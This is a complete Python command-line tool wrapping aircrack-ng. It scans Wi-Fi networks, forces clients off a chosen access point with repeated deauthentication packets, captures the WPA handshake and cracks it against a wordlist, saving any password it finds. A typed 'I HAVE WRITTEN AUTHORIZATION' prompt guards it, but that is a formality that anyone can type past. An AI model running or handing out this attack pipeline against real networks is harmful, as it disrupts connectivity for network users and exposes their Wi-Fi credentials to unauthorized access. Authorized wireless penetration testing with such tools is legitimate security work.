#!/usr/bin/env python3
"""
Aircrack-ng Suite Wrapper
Provides unified interface to aircrack-ng tools for authorized testing
AUTHORIZED USE ONLY - CONTROLLED ENVIRONMENTS
"""

import os
import sys
import subprocess
import argparse
from pathlib import Path
from datetime import datetime
from typing import List, Dict, Optional
from colorama import Fore, Style, init
import time

init(autoreset=True)


class AircrackWrapper:
    """Wrapper for aircrack-ng suite operations"""
    
    def __init__(self, interface: str, output_dir: str = "captures"):
        self.interface = interface
        self.output_dir = output_dir
        self.monitor_interface = None
        os.makedirs(output_dir, exist_ok=True)
        
    def verify_authorization(self) -> bool:
        """Critical authorization verification"""
        print(f"\n{Fore.RED}{'='*70}")
        print(f"{Fore.RED}CRITICAL SECURITY TESTING AUTHORIZATION REQUIRED")
        print(f"{Fore.RED}{'='*70}\n")
        print(f"{Fore.YELLOW}This tool uses offensive security techniques that can:")
        print(f"  - Disrupt network operations")
        print(f"  - Deauthenticate clients")
        print(f"  - Capture sensitive data")
        print(f"  - Be illegal if used without authorization\n")
        print(f"{Fore.WHITE}You MUST have:")
        print(f"  1. Written authorization from network owner")
        print(f"  2. Documented scope of work")
        print(f"  3. Legal compliance verification\n")
        print(f"{Fore.RED}Target Network: {Fore.WHITE}_________________")
        print(f"{Fore.RED}Authorization Holder: {Fore.WHITE}_________________")
        print(f"{Fore.WHITE}\nType 'I HAVE WRITTEN AUTHORIZATION' to proceed: {Fore.RESET}", end='')
        
        response = input().strip()
        if response != 'I HAVE WRITTEN AUTHORIZATION':
            print(f"\n{Fore.RED}[!] Authorization not confirmed. Exiting.")
            return False
        
        print(f"\n{Fore.GREEN}[+] Authorization confirmed. Logging all activities...")
        self._log_authorization()
        return True
    
    def _log_authorization(self):
        """Log authorization confirmation"""
        log_file = f"{self.output_dir}/authorization_log.txt"
        with open(log_file, 'a') as f:
            f.write(f"\n{'='*70}\n")
            f.write(f"Authorization Confirmed: {datetime.now()}\n")
            f.write(f"Interface: {self.interface}\n")
            f.write(f"User: {os.getenv('USER', 'unknown')}\n")
            f.write(f"{'='*70}\n")
    
    def check_aircrack_suite(self) -> bool:
        """Verify aircrack-ng suite is installed"""
        required_tools = [
            'airmon-ng', 'airodump-ng', 'aireplay-ng', 
            'aircrack-ng', 'airbase-ng'
        ]
        
        missing = []
        for tool in required_tools:
            if not self._command_exists(tool):
                missing.append(tool)
        
        if missing:
            print(f"{Fore.RED}[!] Missing aircrack-ng tools: {', '.join(missing)}")
            print(f"{Fore.YELLOW}[*] Install with: sudo apt install aircrack-ng")
            return False
        
        print(f"{Fore.GREEN}[+] All aircrack-ng tools available")
        return True
    
    def _command_exists(self, command: str) -> bool:
        """Check if command exists"""
        return subprocess.run(
            ['which', command],
            capture_output=True
        ).returncode == 0
    
    def enable_monitor_mode(self) -> bool:
        """Enable monitor mode on interface"""
        try:
            print(f"{Fore.YELLOW}[*] Enabling monitor mode on {self.interface}...")
            
            # Kill interfering processes
            print(f"{Fore.YELLOW}[*] Killing interfering processes...")
            subprocess.run(
                ['sudo', 'airmon-ng', 'check', 'kill'],
                capture_output=True
            )
            
            # Enable monitor mode
            result = subprocess.run(
                ['sudo', 'airmon-ng', 'start', self.interface],
                capture_output=True,
                text=True
            )
            
            # Determine monitor interface name (usually wlan0mon or wlan0)
            if 'monitor mode enabled' in result.stdout.lower():
                # Parse output for monitor interface name
                if f"{self.interface}mon" in result.stdout:
                    self.monitor_interface = f"{self.interface}mon"
                else:
                    self.monitor_interface = self.interface
                
                print(f"{Fore.GREEN}[+] Monitor mode enabled on {self.monitor_interface}")
                return True
            else:
                print(f"{Fore.RED}[!] Failed to enable monitor mode")
                print(result.stdout)
                return False
                
        except Exception as e:
            print(f"{Fore.RED}[!] Error enabling monitor mode: {e}")
            return False
    
    def disable_monitor_mode(self):
        """Disable monitor mode"""
        if self.monitor_interface:
            print(f"{Fore.YELLOW}[*] Disabling monitor mode...")
            subprocess.run(
                ['sudo', 'airmon-ng', 'stop', self.monitor_interface],
                capture_output=True
            )
            print(f"{Fore.GREEN}[+] Monitor mode disabled")
    
    def scan_networks(self, duration: int = 30) -> str:
        """Scan for networks and save to file"""
        if not self.monitor_interface:
            print(f"{Fore.RED}[!] Monitor mode not enabled")
            return None
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        output_prefix = f"{self.output_dir}/scan_{timestamp}"
        
        print(f"\n{Fore.CYAN}[*] Scanning for networks ({duration} seconds)...")
        print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop early\n")
        
        try:
            # Run airodump-ng
            subprocess.run(
                [
                    'sudo', 'airodump-ng',
                    '-w', output_prefix,
                    '--output-format', 'csv,cap',
                    self.monitor_interface
                ],
                timeout=duration
            )
        except subprocess.TimeoutExpired:
            pass
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Scan stopped by user")
        
        # Find the generated CSV file
        csv_file = f"{output_prefix}-01.csv"
        if os.path.exists(csv_file):
            print(f"{Fore.GREEN}[+] Scan results saved to {csv_file}")
            self._parse_scan_results(csv_file)
            return csv_file
        else:
            print(f"{Fore.RED}[!] Scan file not found")
            return None
    
    def _parse_scan_results(self, csv_file: str):
        """Parse and display scan results"""
        try:
            with open(csv_file, 'r', errors='ignore') as f:
                lines = f.readlines()
            
            print(f"\n{Fore.CYAN}{'='*90}")
            print(f"{Fore.GREEN}{'BSSID':<20} {'Channel':<8} {'Power':<8} {'Encryption':<12} {'ESSID':<30}")
            print(f"{Fore.CYAN}{'='*90}")
            
            in_ap_section = False
            for line in lines:
                if 'BSSID' in line and 'First time seen' in line:
                    in_ap_section = True
                    continue
                if 'Station MAC' in line:
                    break
                if in_ap_section and line.strip():
                    parts = line.split(',')
                    if len(parts) >= 14:
                        bssid = parts[0].strip()
                        channel = parts[3].strip()
                        power = parts[8].strip()
                        encryption = parts[5].strip()
                        essid = parts[13].strip()
                        
                        if bssid and bssid != 'BSSID':
                            print(f"{Fore.WHITE}{bssid:<20} {channel:<8} {power:<8} {encryption:<12} {essid:<30}")
            
            print(f"{Fore.CYAN}{'='*90}\n")
            
        except Exception as e:
            print(f"{Fore.RED}[!] Error parsing results: {e}")
    
    def capture_handshake(
        self, 
        bssid: str, 
        channel: int, 
        essid: str = None,
        duration: int = 300,
        deauth: bool = True
    ) -> Optional[str]:
        """Capture WPA handshake"""
        if not self.monitor_interface:
            print(f"{Fore.RED}[!] Monitor mode not enabled")
            return None
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        bssid_clean = bssid.replace(':', '')
        output_prefix = f"{self.output_dir}/capture_{bssid_clean}_{timestamp}"
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}WPA/WPA2 Handshake Capture")
        print(f"{Fore.CYAN}{'='*70}")
        print(f"{Fore.WHITE}Target BSSID: {bssid}")
        print(f"{Fore.WHITE}Channel: {channel}")
        if essid:
            print(f"{Fore.WHITE}ESSID: {essid}")
        print(f"{Fore.WHITE}Duration: {duration}s")
        print(f"{Fore.WHITE}Deauth: {'Enabled' if deauth else 'Disabled'}\n")
        
        # Start airodump-ng in background
        print(f"{Fore.YELLOW}[*] Starting packet capture...")
        airodump_cmd = [
            'sudo', 'airodump-ng',
            '-c', str(channel),
            '--bssid', bssid,
            '-w', output_prefix,
            '--output-format', 'pcap',
            self.monitor_interface
        ]
        
        airodump_process = subprocess.Popen(
            airodump_cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE
        )
        
        # Wait a bit for capture to start
        time.sleep(3)
        
        # Send deauth if enabled
        if deauth:
            print(f"{Fore.YELLOW}[*] Sending deauthentication packets...")
            for i in range(3):
                subprocess.run(
                    [
                        'sudo', 'aireplay-ng',
                        '--deauth', '10',
                        '-a', bssid,
                        self.monitor_interface
                    ],
                    capture_output=True,
                    timeout=5
                )
                time.sleep(2)
            print(f"{Fore.GREEN}[+] Deauth packets sent")
        
        # Continue capturing
        print(f"{Fore.YELLOW}[*] Listening for handshake...")
        print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop\n")
        
        try:
            airodump_process.wait(timeout=duration)
        except subprocess.TimeoutExpired:
            airodump_process.terminate()
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Capture stopped by user")
            airodump_process.terminate()
        
        # Check for captured file
        cap_file = f"{output_prefix}-01.cap"
        if os.path.exists(cap_file):
            print(f"\n{Fore.GREEN}[+] Capture saved to {cap_file}")
            
            # Verify handshake
            if self._verify_handshake(cap_file, bssid):
                print(f"{Fore.GREEN}[✓] WPA handshake captured successfully!")
                return cap_file
            else:
                print(f"{Fore.YELLOW}[!] Handshake not detected in capture")
                print(f"{Fore.YELLOW}[*] File saved anyway - may contain partial data")
                return cap_file
        else:
            print(f"{Fore.RED}[!] Capture file not found")
            return None
    
    def _verify_handshake(self, cap_file: str, bssid: str) -> bool:
        """Verify if handshake was captured"""
        try:
            result = subprocess.run(
                ['aircrack-ng', cap_file],
                capture_output=True,
                text=True,
                timeout=10
            )
            
            # Check if handshake is mentioned in output
            return 'handshake' in result.stdout.lower()
        except:
            return False
    
    def crack_handshake(
        self, 
        cap_file: str, 
        wordlist: str,
        bssid: str = None,
        essid: str = None
    ) -> Optional[str]:
        """Attempt to crack captured handshake"""
        if not os.path.exists(cap_file):
            print(f"{Fore.RED}[!] Capture file not found: {cap_file}")
            return None
        
        if not os.path.exists(wordlist):
            print(f"{Fore.RED}[!] Wordlist not found: {wordlist}")
            return None
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}WPA/WPA2 Password Cracking")
        print(f"{Fore.CYAN}{'='*70}")
        print(f"{Fore.WHITE}Capture file: {cap_file}")
        print(f"{Fore.WHITE}Wordlist: {wordlist}")
        if bssid:
            print(f"{Fore.WHITE}Target BSSID: {bssid}")
        if essid:
            print(f"{Fore.WHITE}Target ESSID: {essid}\n")
        
        print(f"{Fore.YELLOW}[*] Starting aircrack-ng...\n")
        
        cmd = ['aircrack-ng', '-w', wordlist]
        if bssid:
            cmd.extend(['-b', bssid])
        if essid:
            cmd.extend(['-e', essid])
        cmd.append(cap_file)
        
        try:
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True
            )
            
            print(result.stdout)
            
            # Check if key was found
            if 'KEY FOUND' in result.stdout:
                # Extract the key
                for line in result.stdout.split('\n'):
                    if 'KEY FOUND' in line:
                        key = line.split('[')[1].split(']')[0].strip()
                        print(f"\n{Fore.GREEN}[✓] Password found: {key}")
                        
                        # Save to file
                        result_file = f"{cap_file}.cracked.txt"
                        with open(result_file, 'w') as f:
                            f.write(f"Password: {key}\n")
                            f.write(f"Capture: {cap_file}\n")
                            f.write(f"Date: {datetime.now()}\n")
                        
                        return key
            else:
                print(f"\n{Fore.RED}[!] Password not found in wordlist")
                return None
                
        except Exception as e:
            print(f"{Fore.RED}[!] Error during cracking: {e}")
            return None


def main():
    """Main execution"""
    parser = argparse.ArgumentParser(
        description='Aircrack-ng Suite Wrapper - Authorized Testing Only'
    )
    parser.add_argument(
        '--interface', '-i',
        required=True,
        help='Wireless interface'
    )
    parser.add_argument(
        '--action', '-a',
        choices=['scan', 'capture', 'crack', 'monitor-on', 'monitor-off'],
        required=True,
        help='Action to perform'
    )
    parser.add_argument(
        '--bssid', '-b',
        help='Target BSSID (for capture)'
    )
    parser.add_argument(
        '--channel', '-c',
        type=int,
        help='Target channel (for capture)'
    )
    parser.add_argument(
        '--essid', '-e',
        help='Target ESSID (optional)'
    )
    parser.add_argument(
        '--duration', '-d',
        type=int,
        default=300,
        help='Capture/scan duration in seconds'
    )
    parser.add_argument(
        '--no-deauth',
        action='store_true',
        help='Disable deauthentication (passive capture)'
    )
    parser.add_argument(
        '--capture-file',
        help='Capture file to crack'
    )
    parser.add_argument(
        '--wordlist', '-w',
        help='Wordlist for cracking'
    )
    
    args = parser.parse_args()
    
    wrapper = AircrackWrapper(args.interface)
    
    # Verify authorization
    if not wrapper.verify_authorization():
        sys.exit(1)
    
    # Check tools
    if not wrapper.check_aircrack_suite():
        sys.exit(1)
    
    # Execute action
    if args.action == 'monitor-on':
        wrapper.enable_monitor_mode()
    
    elif args.action == 'monitor-off':
        wrapper.disable_monitor_mode()
    
    elif args.action == 'scan':
        if wrapper.enable_monitor_mode():
            try:
                wrapper.scan_networks(args.duration)
            finally:
                wrapper.disable_monitor_mode()
    
    elif args.action == 'capture':
        if not args.bssid or not args.channel:
            print(f"{Fore.RED}[!] --bssid and --channel required for capture")
            sys.exit(1)
        
        if wrapper.enable_monitor_mode():
            try:
                wrapper.capture_handshake(
                    args.bssid,
                    args.channel,
                    args.essid,
                    args.duration,
                    not args.no_deauth
                )
            finally:
                wrapper.disable_monitor_mode()
    
    elif args.action == 'crack':
        if not args.capture_file or not args.wordlist:
            print(f"{Fore.RED}[!] --capture-file and --wordlist required for cracking")
            sys.exit(1)
        
        wrapper.crack_handshake(
            args.capture_file,
            args.wordlist,
            args.bssid,
            args.essid
        )


if __name__ == '__main__':
    main()
